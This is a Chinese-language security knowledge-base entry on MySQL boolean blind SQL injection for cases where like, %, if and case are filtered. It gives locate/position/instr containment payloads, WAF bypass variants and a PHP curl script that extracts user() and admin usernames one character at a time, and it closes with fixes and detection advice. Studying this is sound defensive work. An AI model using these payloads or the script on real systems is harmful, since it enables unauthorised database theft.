---
id: web-generic-sqli-like-filtered-locate-position-instr-blind
title: MySQL LIKE/%/IF/CASE 被过滤时的布尔盲注替代：locate/position/instr 子串匹配 + substring 定窗与 length 引导左右扩展爆破
type: scenario
domain: web
path: web/generic/sqli
technique: sqli-blind-like-filter-locate-position-instr-substring-oracle
tags:
- sqli
- mysql
- blind-sqli
- waf-bypass
- locate
- position
- instr
- substring
- binary
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1336
  verified_at: '2026-12-16T23:25:35+08:00'
  notes: 已对照原文全文与图片核对：like/%/if/CASE 被过滤时用 locate/position/instr>0 做包含布尔 oracle、substring 定窗与 length 定长后左右扩展爆破、BINARY 区分大小写、PHP size_download 判定均与原文一致；无组件版本信息；dedup 复核其余候选均非同链。
url: /docs/web/generic/sqli/web-generic-sqli-like-filtered-locate-position-instr-blind/
draft: false
kb_aliases:
- LIKE 被过滤的盲注替代
- locate 盲注
- position 盲注
- instr 盲注
- MySQL 不用 like 的布尔盲注
- locate BINARY 左右扩展爆破
---

## 一句话结论

MySQL 注入点把 `like`、`%`、`if`、`case` 都过滤且页面无回显时，可用 `locate(substr,str)`、`position(substr IN str)`、`instr(str,substr)` 的返回值 `>0` 构造“子串是否存在”的布尔 oracle，再配合 `substring(expr,pos,len)` 固定窗口（或先用 `length()` 定长后对已知片段做左右扩展）完成逐字符盲注。

## 原理

- `locate(s, str)`、`position(s IN str)`、`instr(str, s)` 三个函数都在 `str` 中查找子串 `s`，命中返回起始位置（>0），未命中返回 0。放进 `WHERE 条件 AND locate(...)>0` 后，命中与否表现为查询有行/Empty set（或页面内容长度差异），天然是布尔盲注的判定表达式，不需要 `if`/`case` 分支。
- 与 `like 'prefix%'` 不同，这三个函数是“任意位置包含匹配”而非锚定在首部：测试 `a1` 为真只说明串里某处出现 `a1`，`a1a` 也会真，无法确定这是第几位的数据。因此必须解决“定位”问题，有两种办法：
  1. 用 `substring(expr, pos, len)` 把表达式截成固定位置、固定长度的窗口再做包含判断（等价于常规布尔盲注）；
  2. 利用 `length(expr)` 先得到总长度，再从任意命中片段出发向左右两端一次扩展一个字符（试探 `片段+c` 与 `c+片段` 是否仍被包含），直到片段长度等于总长度——即“左右扩展爆破”。
- MySQL 字符串比较默认不区分大小写，`locate`/`position`/`instr` 也按当前排序规则比较，因此需要 `BINARY`（或 `COLLATE utf8_bin`）让候选字符的大小写可区分，否则 `'r'` 能匹配 `'R'`。
- 判定的统计口径用响应 `size_download`（或结果集行数/内容哈希）是否与正常请求一致，不依赖具体回显内容。

## 触发条件

- 存在 SQL 注入点，注入位置可拼接 `AND` 布尔条件（数字型或引号闭合后）。
- WAF/黑名单过滤了 `like`、`%`、`if`、`case`（以及常见的 `and`/空格以外的关键词），页面无 UNION/报错回显，只能盲注。
- 目标为 MySQL/MariaDB（`locate`/`position`/`instr`/`substring`/`length`/`BINARY` 均原生可用）；Oracle 的 `instr` 也可作同类包含 oracle。
- 注入请求可携带注释收尾（如 `-- a` 或 `#`），且每个请求只做一个二元判断。

## 利用步骤

1. 确认注入与布尔通道：比较恒真条件与恒假条件的响应长度/状态（例如 `' and 1=1 -- a` 与 `' and 1=2 -- a`），确定命中时的回显基线。
2. 用过滤黑名单外的函数重建匹配：`locate('前缀', substring(目标,1,n))>0`、`position('前缀' IN substring(目标,1,n))` 或 `instr(substring(目标,1,n),'前缀')>0`。
3. 若 `substring` 可用：按位置逐窗口截取，窗口内逐字符集盲注（`locate(候选串, substring(expr,pos,i))>0`），与标准布尔盲注等价；加 `BINARY` 区分大小写。
4. 若想避免逐位 `substring`：先用 `length(expr)=i` 二分/遍历定长；随后维护一个已知在目标串中出现的片段 `frag`，对每个候选字符 `c` 先测 `locate(BINARY '<frag><c>', expr)>0`（向右扩展），否则测 `locate(BINARY '<c><frag>', expr)>0`（向左扩展），命中就更新 `frag`；直到 `length(frag)` 等于目标长度。
5. 字符集要覆盖目标数据可能出现的符号（大小写字母、数字、常见符号 `@ . / : _ -` 等）；输出每一步的 `frag` 便于观察。
6. 表数据字段同样可直接作为 `expr`，如 `substring((SELECT username FROM tdb_admin LIMIT 0,1),1,2)`。

## PoC

恒真/恒假通道确认：

```sql
select * from test where test=1 and locate('r1', substring(user(),1,2))>0; -- Empty set
select * from test where test=1 and locate('ro', substring(user(),1,2))>0; -- 原页面有行
```

三种等价包含 oracle（以 `user()` 前两位为 `ro` 为例）：

```sql
select * from test where test=1 and locate('ro', substring(user(),1,2))>0;
select * from test where test=1 and position('ro' IN substring(user(),1,2));
select * from test where test=1 and instr(substring(user(),1,2), 'ro')>0;
```

读取表字段：

```sql
select * from test where test=1 and locate('ad', substring((SELECT username FROM test.tdb_admin limit 0,1),1,2))>0;
```

左右扩展爆破（先 `length(user())=14`，再交替试探右扩展与左扩展，带 `BINARY`）：

```sql
-- 右扩展：当前 frag='ocalho'，追加候选 s
' and locate(BINARY 'ocalhos', user())>0 -- a
-- 左扩展：测得 '@ocalho' 命中后继续往前补字符
' and locate(BINARY '@ocalho', user())>0 -- a
```

PHP 脚本核心循环（curl 发请求，比较 `size_download` 与基线一致即命中）：

```php
// 查询长度
while (true) {
    $r = curl($url . urlencode("' and length(user())=" . $i . "-- a"));
    if ($r['size_download'] === $result_size) { $user_size = $i; break; }
    $i++;
}
// 左右扩展
$user_data = '';
while (strlen($user_data) !== $user_size) {
    foreach ($payload as $c) {
        $r = curl($url . urlencode("' and locate(BINARY '" . $user_data . $c . "', user())>0 -- a"));
        if ($r['size_download'] === $result_size) { $user_data .= $c; continue; }
        $r = curl($url . urlencode("' and locate(BINARY '" . $c . $user_data . "', user())>0 -- a"));
        if ($r['size_download'] === $result_size) { $user_data = $c . $user_data; continue; }
    }
}
```

说明：字母表至少包含大小写字母、数字与 `!@#$%^&*()_+=|{}[];:'"<>,.?/\`~- ` 等符号；不写 `BINARY` 时大写/小写会互相命中，结果可能混入大小写变体。

## 变体与关联

- 变体：`substring` 也被过滤时，用 `mid(expr,pos,len)`、`left`/`right` 定位窗口，或完全依赖左右扩展 + `length` 而不截取。
- 变体：`locate`/`position`/`instr` 同样被过滤时，用 `regexp`/`rlike 'prefix'`、`strcmp(left(expr,n),'prefix')=0`、`hex(substring(...)) like ...` 等重建前缀比较。
- 变体：`if`/`case` 被过滤时无需分支语法，直接 `AND locate(...)>0`；需要时间侧信道时再换 `sleep`/`benchmark`。
- 关联：[[web-generic-sqli-blind-filter-bypass-functions]]（IF/SLEEP/AND/OR 被过滤时的时间与布尔替代原语）。
- 关联：[[web-generic-sqli-boolean-blind-length-substr-intruder]]（标准长度+substr 布尔盲注流程）。
- 关联：[[web-generic-sqli-regexp-like-prefix-blind-backslash-escape-hex-login]]（前缀匹配盲注的另一条实现路径）。

## 检测与防御

- 修复：所有 SQL 参数化/预编译，不把用户输入拼进 `WHERE` 条件。
- 加固：WAF 黑名单不应只拦 `like`/`if`/`case`，还需覆盖 `locate`、`position`、`instr`、`substring`、`mid`、`length`、`binary`、`rlike`/`regexp` 等盲注常用函数组合与 `>0` 比较形态。
- 检测：同一参数短时间内高频重复、仅比较函数参数逐字符变化的请求；`length(...) = n` 型遍历；响应长度稳定在“有行/无行”两档之间跳变。
- 加固：数据库账号最小权限、开启慢查询/审计，对同源高频查询限速与封禁。
